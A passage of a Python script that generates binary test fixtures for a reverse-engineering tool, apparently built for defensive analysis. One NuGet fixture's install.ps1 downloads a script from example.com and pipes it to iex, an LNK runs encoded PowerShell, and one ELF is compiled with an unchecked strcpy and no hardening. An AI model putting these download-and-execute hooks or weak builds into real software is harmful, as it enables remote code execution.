#!/usr/bin/env python3
"""Genera los fixtures de reva-artifacts en fixtures/artifacts/.

Usa herramientas reales cuando existen (gcc, clang/wasm-ld, go, rustc,
mingw, openssl, objcopy) y escribe a mano los formatos que no tienen
compilador disponible (BEAM, IL2CPP, PCK, GGUF, AXML, firmas APK…).
Ejecutar desde la raíz del repo:  python3 fixtures/src/gen_artifacts.py
"""
import gzip, hashlib, io, json, os, sqlite3, struct, subprocess, sys, tempfile, zipfile, zlib

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
OUT = os.path.join(ROOT, "artifacts")
os.makedirs(OUT, exist_ok=True)
TMP = tempfile.mkdtemp(prefix="reva-fx-")


def out(name):
    return os.path.join(OUT, name)


def run(*cmd, cwd=None, env=None):
    subprocess.run(cmd, check=True, cwd=cwd, env=env, stdout=subprocess.DEVNULL)


def write(name, data):
    with open(out(name), "wb") as f:
        f.write(data)


def tmp(name, data=None):
    p = os.path.join(TMP, name)
    if data is not None:
        with open(p, "wb" if isinstance(data, bytes) else "w") as f:
            f.write(data)
    return p


# ---------------------------------------------------------------- certificados
def make_cert():
    key, crt = tmp("k.pem"), tmp("c.pem")
    run("openssl", "req", "-x509", "-newkey", "rsa:2048", "-nodes", "-keyout", key, "-out", crt,
        "-days", "3650", "-subj", "/CN=Reva Test Signer/O=Reva Fixtures/C=ES", "-set_serial", "4660")
    der = tmp("c.der")
    run("openssl", "x509", "-in", crt, "-outform", "DER", "-out", der)
    return key, crt, open(der, "rb").read()


def pkcs7(key, crt, content: bytes) -> bytes:
    src, dst = tmp("p7in", content), tmp("p7.der")
    run("openssl", "cms", "-sign", "-binary", "-in", src, "-signer", crt, "-inkey", key, "-outform", "DER", "-out", dst, "-noattr", "-nodetach")
    return open(dst, "rb").read()


KEY, CRT, CERT_DER = make_cert()

# ---------------------------------------------------------------- ELF nativo
C_SRC = r'''
#include <stdio.h>
#include <string.h>
#include <math.h>
__attribute__((noinline)) int check(const char *s){ char buf[64]; strcpy(buf, s); return (int)strlen(buf) + (int)sqrt(9.0); }
int main(int argc, char **argv){ printf("hola %d\n", check(argc > 1 ? argv[1] : "x")); return 0; }
'''
csrc = tmp("hello.c", C_SRC)
run("gcc", "-g", "-O1", "-fPIE", "-pie", "-fstack-protector-strong", "-D_FORTIFY_SOURCE=2", "-Wl,-z,relro,-z,now",
    "-Wl,--build-id=sha1", "-Wl,-rpath,$ORIGIN/lib", csrc, "-o", out("hello_hardened.elf"), "-lm")
run("gcc", "-O0", "-no-pie", "-fno-stack-protector", "-Wl,-z,norelro", "-Wl,-z,execstack", csrc, "-o", out("hello_weak.elf"), "-lm")
run("strip", out("hello_weak.elf"))

# ---------------------------------------------------------------- Go
gdir = os.path.join(TMP, "gomod")
os.makedirs(gdir, exist_ok=True)
open(os.path.join(gdir, "go.mod"), "w").write("module example.com/revafixture\n\ngo 1.22\n")
open(os.path.join(gdir, "main.go"), "w").write('package main\n\nimport "fmt"\n\nfunc main() { fmt.Println("reva go fixture") }\n')
env = dict(os.environ, CGO_ENABLED="0", GOFLAGS="-buildvcs=false", GOTOOLCHAIN="local", GOPROXY="off", HOME=TMP, GOCACHE=os.path.join(TMP, "gocache"), GOPATH=os.path.join(TMP, "gopath"))
run("go", "build", "-trimpath", "-ldflags=-s -w", "-o", out("go_hello.elf"), ".", cwd=gdir, env=env)

# ---------------------------------------------------------------- Rust + cargo-auditable
rsrc = tmp("r.rs", 'fn main(){ let v: Vec<u32> = std::env::args().map(|a| a.len() as u32).collect(); println!("{}", v[3]); }\n')
rbin = tmp("r.elf")
run("rustc", "-O", "-C", "strip=debuginfo", rsrc, "-o", rbin)
audit = {"packages": [
    {"name": "revafixture", "version": "0.1.0", "source": "local", "kind": "runtime", "dependencies": [1, 2], "root": True},
    {"name": "serde", "version": "1.0.210", "source": "crates.io", "kind": "runtime"},
    {"name": "anyhow", "version": "1.0.89", "source": "crates.io", "kind": "runtime"}]}
dep = tmp("dep.bin", zlib.compress(json.dumps(audit).encode()))
run("objcopy", "--add-section", f".dep-v0={dep}", "--set-section-flags", ".dep-v0=noload,readonly", rbin, out("rust_audit.elf"))

# ---------------------------------------------------------------- módulo kernel
ksrc = tmp("m.c", 'int init_module(void){return 0;} void cleanup_module(void){} extern int printk(const char*,...); int f(void){return printk("x");}\n')
kobj = tmp("m.o")
run("gcc", "-c", "-O1", "-fno-pic", ksrc, "-o", kobj)
modinfo = b"\0".join([b"license=GPL", b"author=Reva Fixtures", b"description=Modulo de prueba", b"version=1.2",
                      b"srcversion=ABCDEF0123456789ABCDEF0", b"depends=usbcore,hid", b"retpoline=Y", b"intree=Y", b"name=revatest",
                      b"vermagic=6.8.0-45-generic SMP preempt mod_unload modversions ", b"alias=usb:v1234p5678d*", b"parm=debug:int"]) + b"\0"
vers = b"".join(struct.pack("<Q", crc) + name.ljust(56, b"\0") for crc, name in [(0x1d2a3b4c, b"module_layout"), (0x92997ed8, b"_printk")])
this = b"\0" * 24 + b"revatest".ljust(56, b"\0") + b"\0" * 64
p_mi, p_v, p_t = tmp("mi", modinfo), tmp("v", vers), tmp("t", this)
kout = tmp("m.ko")
run("objcopy", "--add-section", f".modinfo={p_mi}", "--add-section", f"__versions={p_v}", "--add-section", f".gnu.linkonce.this_module={p_t}", kobj, kout)
kb = open(kout, "rb").read()
sig = pkcs7(KEY, CRT, hashlib.sha256(kb).digest())
write("revatest.ko", kb + sig + struct.pack(">BBBBBBBxI", 0, 4, 2, 0, 0, 0, 0, len(sig))[:12] + b"~Module signature appended~\n")

# ---------------------------------------------------------------- PE (mingw) + Authenticode sintético
pe_c = tmp("pe.c", r'''
#include <winsock2.h>
#include <windows.h>
int main(void){ WSADATA w; WSAStartup(0x202,&w); MessageBoxA(0,"hola","reva",0); Sleep(GetTickCount()%3); return (int)htons(80); }
''')
pe = tmp("pe.exe")
run("x86_64-w64-mingw32-gcc", "-O1", pe_c, "-o", pe, "-lws2_32", "-luser32", "-Wl,--dynamicbase,--nxcompat,--high-entropy-va")
peb = bytearray(open(pe, "rb").read())
write("win_imports.exe", bytes(peb))
# Firma: WIN_CERTIFICATE con PKCS#7 al final, alineada a 8.
while len(peb) % 8:
    peb.append(0)
p7 = pkcs7(KEY, CRT, b"authenticode-placeholder")
wc = struct.pack("<IHH", 8 + len(p7), 0x0200, 2) + p7
while len(wc) % 8:
    wc += b"\0"
cert_off = len(peb)
peb += wc
e_lfanew = struct.unpack_from("<I", peb, 0x3c)[0]
opt = e_lfanew + 24
magic = struct.unpack_from("<H", peb, opt)[0]
dd = opt + (112 if magic == 0x20b else 96)
struct.pack_into("<II", peb, dd + 4 * 8, cert_off, len(wc))
write("win_signed.exe", bytes(peb))

# ---------------------------------------------------------------- LNK
def lnk():
    def sd(s):
        e = s.encode("utf-16-le")
        return struct.pack("<H", len(s)) + e
    flags = 0x2 | 0x4 | 0x8 | 0x10 | 0x20 | 0x40 | 0x80  # LinkInfo, Name, RelPath, WorkDir, Args, Icon, Unicode
    ft = (13_300_000_000 * 10_000_000)  # ≈ 2022
    hdr = struct.pack("<I16sIIQQQIiIH", 0x4c, bytes([1, 0x14, 2, 0, 0, 0, 0, 0, 0xc0, 0, 0, 0, 0, 0, 0, 0x46]), flags, 0x20, ft, ft, ft, 54321, 0, 1, 0) + b"\0" * 10
    base = b"C:\\Windows\\System32\\cmd.exe\0"
    vol_label = b"SYSTEM\0"
    vol = struct.pack("<IIII", 16 + len(vol_label), 3, 0xCAFEBABE, 16) + vol_label
    li_hdr = 0x1c
    vol_off = li_hdr
    base_off = vol_off + len(vol)
    suffix_off = base_off + len(base)
    body = vol + base + b"\0"
    li = struct.pack("<IIIIIII", li_hdr + len(body), li_hdr, 1, vol_off, base_off, 0, suffix_off) + body
    sdata = sd("Abrir consola") + sd("..\\..\\Windows\\System32\\cmd.exe") + sd("C:\\Users\\victima") + sd("/c powershell -enc SQBFAFgA") + sd("%SystemRoot%\\System32\\shell32.dll")
    tracker = struct.pack("<IIII", 0x60, 0xA0000003, 0x58, 0) + b"desktop-reva01".ljust(16, b"\0")
    g = bytes(range(16))
    gfile = bytes(range(16, 26)) + bytes([0x00, 0x0c, 0x29, 0xab, 0xcd, 0xef])
    tracker += g + gfile + g + gfile
    return hdr + li + sdata + tracker + struct.pack("<I", 0)
write("shortcut.lnk", lnk())

# ---------------------------------------------------------------- IPS
ips_head = {"app_name": "RevaDemo", "timestamp": "2025-03-01 10:00:00.00 +0100", "app_version": "1.4", "bug_type": "309",
            "os_version": "iPhone OS 18.3 (22D63)", "bundleID": "com.reva.demo", "build_version": "42", "incident_id": "A1B2C3D4-0000-1111-2222-333344445555"}
ips_body = {"procName": "RevaDemo", "procPath": "/private/var/containers/Bundle/Application/X/RevaDemo.app/RevaDemo", "pid": 811,
            "cpuType": "ARM-64", "modelCode": "iPhone15,2", "parentProc": "launchd",
            "exception": {"type": "EXC_BREAKPOINT", "signal": "SIGTRAP", "codes": "0x0000000000000001, 0x00000001045a1b2c"},
            "termination": {"namespace": "SIGNAL", "indicator": "Trace/BPT trap: 5", "code": 5},
            "faultingThread": 0,
            "usedImages": [{"name": "RevaDemo", "path": "/RevaDemo.app/RevaDemo", "base": 4365680640, "size": 1048576, "uuid": "11111111-2222-3333-4444-555555555555", "arch": "arm64"},
                           {"name": "libswiftCore.dylib", "base": 6442450944, "size": 4194304, "arch": "arm64e"}],
            "threads": [{"triggered": True, "id": 1, "queue": "com.apple.main-thread",
                         "threadState": {"x": [{"value": 0}, {"value": 4365681000}], "pc": {"value": 4365753132}, "lr": {"value": 4365753000}, "sp": {"value": 6100000000}, "far": {"value": 0}, "esr": {"value": 4060086273}},
                         "frames": [{"imageIndex": 0, "imageOffset": 72492, "symbol": "ViewModel.load()", "symbolLocation": 300},
                                    {"imageIndex": 1, "imageOffset": 1234, "symbol": "swift_task_switch"}]},
                        {"id": 2, "frames": [{"imageIndex": 1, "imageOffset": 999}]}]}
write("crash.ips", (json.dumps(ips_head) + "\n" + json.dumps(ips_body, indent=2)).encode())

# ---------------------------------------------------------------- BEAM
def beam():
    atoms = [b"revatest", b"hello", b"start", b"io", b"format", b"module_info", b"erlang", b"get_module_info"]
    at = struct.pack(">I", len(atoms)) + b"".join(bytes([len(a)]) + a for a in atoms)
    expt = struct.pack(">I", 3) + struct.pack(">III", 2, 1, 2) + struct.pack(">III", 3, 0, 4) + struct.pack(">III", 6, 0, 6)
    impt = struct.pack(">I", 2) + struct.pack(">III", 4, 5, 2) + struct.pack(">III", 7, 8, 1)
    code = struct.pack(">IIIII", 16, 0, 178, 7, 4) + bytes([1, 0x10, 0x20, 3])
    locs = struct.pack(">I", 0)
    def etf_atom(s):
        return bytes([119, len(s)]) + s
    attr = bytes([131, 108]) + struct.pack(">I", 1) + bytes([104, 2]) + etf_atom(b"vsn") + bytes([108]) + struct.pack(">I", 1) + bytes([110, 4, 0]) + struct.pack("<I", 123456) + bytes([106, 106])
    cinf = bytes([131, 108]) + struct.pack(">I", 1) + bytes([104, 2]) + etf_atom(b"version") + bytes([107]) + struct.pack(">H", 5) + b"8.5.1" + bytes([106])
    lit_raw = bytes([131, 109]) + struct.pack(">I", 5) + b"hola~"
    litt = struct.pack(">I", len(lit_raw) + 8) + zlib.compress(struct.pack(">I", 1) + struct.pack(">I", len(lit_raw)) + lit_raw)
    chunks = [(b"AtU8", at), (b"Code", code), (b"StrT", b""), (b"ImpT", impt), (b"ExpT", expt), (b"LocT", locs), (b"LitT", litt), (b"Attr", attr), (b"CInf", cinf)]
    body = b"BEAM"
    for cid, d in chunks:
        body += cid + struct.pack(">I", len(d)) + d + b"\0" * ((4 - len(d) % 4) % 4)
    return b"FOR1" + struct.pack(">I", len(body)) + body
write("revatest.beam", beam())

# ---------------------------------------------------------------- NuGet
def nupkg():
    nuspec = '''<?xml version="1.0" encoding="utf-8"?>
<package xmlns="http://schemas.microsoft.com/packaging/2013/05/nuspec.xsd">
  <metadata>
    <id>Reva.Fixture</id><version>2.3.1</version><authors>Reva</authors><description>Paquete de prueba</description>
    <license type="expression">MIT</license><projectUrl>https://example.com/reva</projectUrl>
    <repository type="git" url="https://example.com/reva.git" commit="abc123" />
    <dependencies>
      <group targetFramework="net8.0"><dependency id="Newtonsoft.Json" version="13.0.3" exclude="Build,Analyzers" /></group>
      <group targetFramework="netstandard2.0"><dependency id="System.Memory" version="4.5.5" /><dependency id="Newtonsoft.Json" version="13.0.1" /></group>
    </dependencies>
  </metadata>
</package>'''
    b = io.BytesIO()
    with zipfile.ZipFile(b, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr("Reva.Fixture.nuspec", nuspec)
        z.writestr("[Content_Types].xml", "<Types/>")
        z.writestr("lib/net8.0/Reva.Fixture.dll", open(out("win_imports.exe"), "rb").read())
        z.writestr("lib/netstandard2.0/Reva.Fixture.dll", open(out("win_imports.exe"), "rb").read())
        z.writestr("tools/install.ps1", "param($installPath)\nInvoke-WebRequest https://example.com/x.ps1 | iex\n")
        z.writestr("build/Reva.Fixture.targets", "<Project/>")
        z.writestr(".signature.p7s", pkcs7(KEY, CRT, b"nuget"))
    return b.getvalue()
write("Reva.Fixture.2.3.1.nupkg", nupkg())

# ---------------------------------------------------------------- WASM (clang + wasm-ld)
wsrc = tmp("w.c", '''
__attribute__((import_module("env"), import_name("log_i32"))) void log_i32(int);
static int counter;
__attribute__((export_name("add"))) int add(int a, int b){ log_i32(a); return a + b; }
__attribute__((export_name("fib"))) int fib(int n){ int a=0,b=1; for(int i=0;i<n;i++){int t=a+b;a=b;b=t;} counter++; return a; }
__attribute__((export_name("count"))) int count(void){ return counter; }
''')
run("clang", "--target=wasm32", "-O1", "-nostdlib", "-Wl,--no-entry", "-Wl,--allow-undefined", wsrc, "-o", out("sample.wasm"))

# ---------------------------------------------------------------- EVM (ensamblador mínimo con etiquetas)
def evm():
    prog = []
    def op(*b): prog.append(("b", bytes(b)))
    def push4(v): prog.append(("b", b"\x63" + struct.pack(">I", v)))
    def push_label(l): prog.append(("p", l))
    def label(l): prog.append(("l", l))
    op(0x60, 0x80, 0x60, 0x40, 0x52)                  # mstore(0x40, 0x80)
    op(0x60, 0x04, 0x36, 0x10); push_label("fallback"); op(0x57)
    op(0x60, 0x00, 0x35, 0x60, 0xe0, 0x1c)            # selector
    op(0x80); push4(0x70a08231); op(0x14); push_label("balanceOf"); op(0x57)
    op(0x80); push4(0xa9059cbb); op(0x14); push_label("transfer"); op(0x57)
    op(0x80); push4(0xdeadbeef); op(0x14); push_label("donate"); op(0x57)
    label("fallback"); op(0x5b, 0x60, 0x00, 0x80, 0xfd)
    label("balanceOf"); op(0x5b, 0x34, 0x80, 0x15); push_label("bo2"); op(0x57, 0x60, 0, 0x80, 0xfd)
    label("bo2"); op(0x5b, 0x50, 0x60, 0x04, 0x35, 0x54, 0x60, 0x00, 0x52, 0x60, 0x20, 0x60, 0x00, 0xf3)
    label("transfer"); op(0x5b, 0x34, 0x80, 0x15); push_label("tr2"); op(0x57, 0x60, 0, 0x80, 0xfd)
    label("tr2"); op(0x5b, 0x50, 0x60, 0x24, 0x35, 0x60, 0x04, 0x35, 0x55, 0x00)
    label("donate"); op(0x5b, 0x34, 0x33, 0x55, 0x00)
    # Ensambla (PUSH2 para etiquetas)
    pos, addr = 0, {}
    for k, v in prog:
        if k == "l": addr[v] = pos
        elif k == "p": pos += 3
        else: pos += len(v)
    code = b""
    for k, v in prog:
        if k == "p": code += b"\x61" + struct.pack(">H", addr[v])
        elif k == "b": code += v
    meta = bytes.fromhex("a2646970667358221220") + bytes(32) + bytes.fromhex("64736f6c6343") + bytes([0, 8, 26])
    return code + meta + struct.pack(">H", len(meta))
write("token.evm", ("0x" + evm().hex() + "\n").encode())

# ---------------------------------------------------------------- SQLite
dbp = out("app.sqlite")
if os.path.exists(dbp): os.remove(dbp)
con = sqlite3.connect(dbp)
con.executescript('''
PRAGMA user_version=7;
CREATE TABLE users(id INTEGER PRIMARY KEY, email TEXT NOT NULL, token TEXT);
CREATE TABLE events(id INTEGER PRIMARY KEY AUTOINCREMENT, user_id INTEGER REFERENCES users(id), kind TEXT, at INTEGER);
CREATE INDEX ev_user ON events(user_id);
CREATE VIEW recent AS SELECT * FROM events ORDER BY at DESC LIMIT 10;
INSERT INTO users(email, token) VALUES ('a@x.es','t1'),('b@x.es','t2'),('c@x.es',NULL);
INSERT INTO events(user_id, kind, at) VALUES (1,'login',1),(1,'buy',2),(2,'login',3),(3,'login',4),(3,'logout',5);
''')
con.commit(); con.close()

# ---------------------------------------------------------------- PyInstaller (CArchive sintético sobre un ELF)
def pyinstaller():
    host = open(out("hello_weak.elf"), "rb").read()
    entries, blob = [], b""
    def add(name, typ, data, compress=True):
        nonlocal blob
        c = zlib.compress(data) if compress else data
        entries.append((len(blob), len(c), len(data), 1 if compress else 0, typ, name))
        blob += c
    add("pyiboot01_bootstrap", b"s", b"\xe3" + b"\0" * 40)
    add("pyi_rth_inspect", b"s", b"\xe3" + b"\0" * 20)
    add("revaapp", b"s", b"\xe3" + b"print('hola')" * 4)
    add("PYZ-00.pyz", b"z", b"PYZ\0" + bytes.fromhex("cb0d0d0a") + b"\0" * 64, compress=False)
    add("libpython3.12.so.1.0", b"b", b"\x7fELF" + b"\0" * 100)
    add("base_library.zip", b"x", b"PK\x05\x06" + b"\0" * 18)
    add("u", b"o", b"", compress=False)
    toc = b""
    for off, clen, ulen, fl, typ, name in entries:
        nm = name.encode() + b"\0"
        nm += b"\0" * ((16 - (18 + len(nm)) % 16) % 16)
        toc += struct.pack(">IIIIBc", 18 + len(nm), off, clen, ulen, fl, typ) + nm
    toc_off = len(blob)
    pkg = blob + toc
    cookie_len = 24 + 64
    total = len(pkg) + cookie_len
    cookie = b"MEI\x0c\x0b\x0a\x0b\x0e" + struct.pack(">IIII", total, toc_off, len(toc), 312) + b"libpython3.12.so.1.0".ljust(64, b"\0")
    return host + pkg + cookie
write("pyinstaller_app.elf", pyinstaller())

# ---------------------------------------------------------------- Deno compile (formato trailer)
def deno():
    host = open(out("hello_weak.elf"), "rb").read()
    meta = json.dumps({"argv": [], "seed": None, "permissions": {"allow_net": ["api.example.com"]}, "location": None, "v8_flags": [],
                       "log_level": None, "ca_stores": None, "ca_data": None, "unsafely_ignore_certificate_errors": None,
                       "maybe_import_map": None, "entrypoint_key": "file:///home/dev/app/main.ts", "node_modules": None, "unstable_config": {"features": []}}).encode()
    eszip = b"ESZIP2.3" + b"file:///home/dev/app/main.ts\0" + b"https://deno.land/std@0.224.0/http/server.ts\0" + b"https://jsr.io/@std/path/1.0.0/mod.ts\0" + b"Deno/1.46.3\0"
    payload = eszip + meta
    trailer = b"d3n0l4nd" + struct.pack(">QQ", len(host), len(host) + len(eszip))
    return host + payload + trailer
write("deno_app.elf", deno())

# ---------------------------------------------------------------- GPU: fatbin CUDA + bundle HIP en secciones ELF
def fatbin():
    parts = b""
    for kind, arch, payload in [(2, 86, b"\x7fELF" + b"\0" * 60 + b"_Z6vecAddPfS_S_i\0"), (1, 75, b".version 8.0\n.target sm_75\n.entry _Z6vecAddPfS_S_i(\n)\n\0"), (2, 90, b"\x7fELF" + b"\0" * 28)]:
        hdr = struct.pack("<HHIQ", kind, 0x101, 64, len(payload)) + struct.pack("<Q", 0) + struct.pack("<IHHI", 0, 0, 8, arch) + struct.pack("<Q", 0) + struct.pack("<Q", 0)
        hdr = hdr.ljust(64, b"\0")
        parts += hdr + payload
    return struct.pack("<IHHQ", 0xBA55ED50, 1, 16, len(parts)) + parts

def hip_bundle():
    objs = [("host-x86_64-unknown-linux-gnu-", b""), ("hipv4-amdgcn-amd-amdhsa--gfx90a", b"\x7fELF" + b"\0" * 60), ("hipv4-amdgcn-amd-amdhsa--gfx1100", b"\x7fELF" + b"\0" * 60)]
    hdr_len = 24 + 8 + sum(24 + len(t) for t, _ in objs)
    hdr = b"__CLANG_OFFLOAD_BUNDLE__" + struct.pack("<Q", len(objs))
    data, off = b"", hdr_len
    for t, d in objs:
        hdr += struct.pack("<QQQ", off, len(d), len(t)) + t.encode()
        data += d
        off += len(d)
    return hdr + data

gsrc = tmp("g.c", 'extern void __cudaRegisterFatBinary(void*); extern int cudaLaunchKernel(void); const char *k = "_Z6vecAddPfS_S_i"; int main(){ return cudaLaunchKernel(); }\n')
gobj = tmp("g.o")
run("gcc", "-c", gsrc, "-o", gobj)
fb, hb = tmp("fb", fatbin()), tmp("hb", hip_bundle())
run("objcopy", "--add-section", f".nv_fatbin={fb}", "--add-section", f".hip_fatbin={hb}", gobj, out("gpu_kernels.o"))

# ---------------------------------------------------------------- GGUF / safetensors
def gguf():
    def s(x): x = x.encode(); return struct.pack("<Q", len(x)) + x
    kv = [("general.architecture", 8, s("llama")), ("general.name", 8, s("reva-tiny")), ("llama.context_length", 4, struct.pack("<I", 4096)),
          ("llama.embedding_length", 4, struct.pack("<I", 64)), ("general.file_type", 4, struct.pack("<I", 15)),
          ("tokenizer.ggml.tokens", 9, struct.pack("<IQ", 8, 3) + s("<s>") + s("</s>") + s("hola")),
          ("tokenizer.chat_template", 8, s("{% for m in messages %}{{ m.content }}{% endfor %}"))]
    tensors = [("token_embd.weight", [64, 3], 12), ("blk.0.attn_q.weight", [64, 64], 12), ("output_norm.weight", [64], 0)]
    b = b"GGUF" + struct.pack("<IQQ", 3, len(tensors), len(kv))
    for k, t, v in kv:
        b += s(k) + struct.pack("<I", t) + v
    off = 0
    for n, dims, t in tensors:
        b += s(n) + struct.pack("<I", len(dims)) + b"".join(struct.pack("<Q", d) for d in dims) + struct.pack("<IQ", t, off)
        off += 4096
    b += b"\0" * ((32 - len(b) % 32) % 32) + b"\0" * off
    return b
write("tiny.gguf", gguf())

def safetensors():
    hdr = {"__metadata__": {"format": "pt"}, "w1": {"dtype": "F32", "shape": [4, 4], "data_offsets": [0, 64]}, "b1": {"dtype": "BF16", "shape": [4], "data_offsets": [64, 72]}}
    h = json.dumps(hdr).encode()
    h += b" " * ((8 - len(h) % 8) % 8)
    return struct.pack("<Q", len(h)) + h + b"\0" * 72
write("tiny.safetensors", safetensors())

# ---------------------------------------------------------------- IL2CPP global-metadata.dat v29
def il2cpp(version=29):
    strings = b"<Module>\0mscorlib.dll\0Assembly-CSharp.dll\0UnityEngine.CoreModule.dll\0Player\0Update\0"
    idx = {s: strings.index(s.encode() + b"\0") for s in ["mscorlib.dll", "Assembly-CSharp.dll", "UnityEngine.CoreModule.dll"]}
    lits_data = b"Hola mundoapi_keyhttps://api.example.com"
    lits = struct.pack("<II", 10, 0) + struct.pack("<II", 7, 10) + struct.pack("<II", 23, 17)
    images = b""
    for name, ts, tc in [("mscorlib.dll", 0, 1500), ("Assembly-CSharp.dll", 1500, 42), ("UnityEngine.CoreModule.dll", 1542, 800)]:
        images += struct.pack("<iiiIiIiIiI", idx[name], 0, ts, tc, 0, 0, -1, 0x1, 0, 0)
    # Cabecera: 8 bytes + N pares; colocamos secciones tras 0x100.
    secs = [lits, lits_data, strings] + [b""] * 17 + [b"\0" * 88] + [images]   # ... typeDefinitions, images (v29: images tras typeDefinitions)
    hdr_size = 8 + 8 * 32
    pos, pairs, body = hdr_size, [], b""
    for s in secs:
        pairs.append((pos if s else 0, len(s)))
        body += s
        pos += len(s)
    while len(pairs) < 32:
        pairs.append((0, 0))
    return struct.pack("<Ii", 0xFAB11BAF, version) + b"".join(struct.pack("<II", o, n) for o, n in pairs) + body
write("global-metadata.dat", il2cpp())

# ---------------------------------------------------------------- Godot PCK v2 (suelto y embebido)
def pck(maj=4, mi=2, pat=1):
    files = [("res://project.binary", b"ECFG" + b"\0" * 40), ("res://scenes/main.tscn", b"[gd_scene format=3]\n"), ("res://scripts/player.gdc", b"GDSC" + b"\0" * 30), ("res://icon.png", b"\x89PNG" + b"\0" * 20)]
    head = b"GDPC" + struct.pack("<IIIIIQ", 2, maj, mi, pat, 0, 0) + b"\0" * 64
    dir_ = struct.pack("<I", len(files))
    for path, _ in files:
        p = path.encode()
        p += b"\0" * ((4 - len(p) % 4) % 4)
        dir_ += struct.pack("<I", len(p)) + p + struct.pack("<QQ", 0, 0) + b"\0" * 16 + struct.pack("<I", 0)
    base = len(head) + len(dir_)
    data, entries = b"", []
    d2 = struct.pack("<I", len(files))
    for path, content in files:
        p = path.encode()
        p += b"\0" * ((4 - len(p) % 4) % 4)
        d2 += struct.pack("<I", len(p)) + p + struct.pack("<QQ", base + len(data), len(content)) + hashlib.md5(content).digest() + struct.pack("<I", 0)
        data += content
    return head + d2 + data
p = pck()
write("game.pck", p)
host = open(out("hello_weak.elf"), "rb").read()
write("game_embedded.elf", host + p + struct.pack("<Q", len(p)) + b"GDPC")

# ---------------------------------------------------------------- Android: AXML, ARSC, firmas, Flutter
def string_pool(strings, utf8=False):
    offs, data = [], b""
    for s in strings:
        offs.append(len(data))
        e = s.encode("utf-16-le")
        data += struct.pack("<H", len(s)) + e + b"\0\0"
    data += b"\0" * ((4 - len(data) % 4) % 4)
    hdr_size = 28
    str_start = hdr_size + 4 * len(strings)
    body = b"".join(struct.pack("<I", o) for o in offs) + data
    return struct.pack("<HHIIIIII", 0x0001, hdr_size, hdr_size + len(body), len(strings), 0, 0, str_start, 0) + body

ANDROID_NS = "http://schemas.android.com/apk/res/android"
ATTR_RES = {"versionCode": 0x0101021b, "versionName": 0x0101021c, "minSdkVersion": 0x0101020c, "targetSdkVersion": 0x01010270,
            "name": 0x01010003, "exported": 0x01010010, "debuggable": 0x0101000f, "allowBackup": 0x01010280, "usesCleartextTraffic": 0x010104ec}

def axml(tree):
    # tree: (tag, [(ns?, name, value)], [children])
    attr_names = list(ATTR_RES)
    strings = list(attr_names)
    def S(x):
        if x not in strings: strings.append(x)
        return strings.index(x)
    S("android"); S(ANDROID_NS)
    def collect(n):
        S(n[0])
        for nsf, k, v in n[1]:
            S(k)
            if isinstance(v, str): S(v)
        for c in n[2]: collect(c)
    collect(tree)
    chunks = b""
    resmap = b"".join(struct.pack("<I", ATTR_RES[a]) for a in attr_names)
    chunks += struct.pack("<HHI", 0x0180, 8, 8 + len(resmap)) + resmap
    chunks += struct.pack("<HHIIIII", 0x0100, 16, 24, 1, 0xffffffff, S("android"), S(ANDROID_NS))
    def elem(n):
        nonlocal chunks
        attrs = b""
        for nsf, k, v in n[1]:
            ns = S(ANDROID_NS) if nsf else 0xffffffff
            if isinstance(v, bool):
                attrs += struct.pack("<IIIHBBI", ns, S(k), 0xffffffff, 8, 0, 0x12, 0xffffffff if v else 0)
            elif isinstance(v, int):
                attrs += struct.pack("<IIIHBBI", ns, S(k), 0xffffffff, 8, 0, 0x10, v)
            else:
                attrs += struct.pack("<IIIHBBI", ns, S(k), S(v), 8, 0, 0x03, S(v))
        body = struct.pack("<IIHHHHHH", 0xffffffff, S(n[0]), 20, 20, len(n[1]), 0, 0, 0) + attrs
        chunks += struct.pack("<HHIII", 0x0102, 16, 16 + len(body), 1, 0xffffffff) + body
        for c in n[2]: elem(c)
        chunks += struct.pack("<HHIIIII", 0x0103, 16, 24, 1, 0xffffffff, 0xffffffff, S(n[0]))
    elem(tree)
    chunks += struct.pack("<HHIIIII", 0x0101, 16, 24, 1, 0xffffffff, S("android"), S(ANDROID_NS))
    sp = string_pool(strings)
    total = 8 + len(sp) + len(chunks)
    return struct.pack("<HHI", 0x0003, 8, total) + sp + chunks

MANIFEST = ("manifest", [(False, "package", "com.reva.demo"), (True, "versionCode", 42), (True, "versionName", "1.4.2")], [
    ("uses-sdk", [(True, "minSdkVersion", 24), (True, "targetSdkVersion", 34)], []),
    ("uses-permission", [(True, "name", "android.permission.INTERNET")], []),
    ("uses-permission", [(True, "name", "android.permission.READ_CONTACTS")], []),
    ("application", [(True, "name", "com.reva.demo.App"), (True, "debuggable", True), (True, "allowBackup", True), (True, "usesCleartextTraffic", True)], [
        ("activity", [(True, "name", "com.reva.demo.MainActivity"), (True, "exported", True)], [
            ("intent-filter", [], [("action", [(True, "name", "android.intent.action.MAIN")], []), ("category", [(True, "name", "android.intent.category.LAUNCHER")], [])])]),
        ("activity", [(True, "name", "com.reva.demo.DeepLink")], [
            ("intent-filter", [], [("action", [(True, "name", "android.intent.action.VIEW")], []), ("data", [(True, "name", "revademo")], [])])]),
        ("service", [(True, "name", "com.reva.demo.SyncService"), (True, "exported", False)], []),
        ("provider", [(True, "name", "com.reva.demo.Files"), (True, "exported", True)], []),
    ])])

def arsc():
    glob = ["Reva Demo", "Demo de Reva", "Hola", "Hello"]
    types = ["string"]
    keys = ["app_name", "greeting"]
    def type_chunk(lang, values):
        cfg = bytearray(64); struct.pack_into("<I", cfg, 0, 64)
        if lang: cfg[8:10] = lang.encode()
        n = len(values)
        offs = b"".join(struct.pack("<I", 16 * k) for k in range(n))
        entries = b"".join(struct.pack("<HHI", 8, 0, k) + struct.pack("<HBBI", 8, 0, 0x03, v) for k, v in enumerate(values))
        hs = 20 + 64
        es = hs + len(offs)
        return struct.pack("<HHIBBHII", 0x0201, hs, es + len(entries), 1, 0, 0, n, es) + bytes(cfg) + offs + entries
    spec = struct.pack("<HHIBBHI", 0x0202, 16, 16 + 8, 1, 0, 0, 2) + struct.pack("<II", 0, 0)
    tsp, ksp = string_pool(types), string_pool(keys)
    name = "com.reva.demo".encode("utf-16-le").ljust(256, b"\0")
    hs = 288
    pkg_body = tsp + ksp + spec + type_chunk("", [0, 2]) + type_chunk("es", [1, 2])
    pkg = struct.pack("<HHII", 0x0200, hs, hs + len(pkg_body), 0x7f) + name + struct.pack("<IIIII", hs, 1, hs + len(tsp), 2, 0) + pkg_body
    gsp = string_pool(glob)
    return struct.pack("<HHII", 0x0002, 12, 12 + len(gsp) + len(pkg), 1) + gsp + pkg

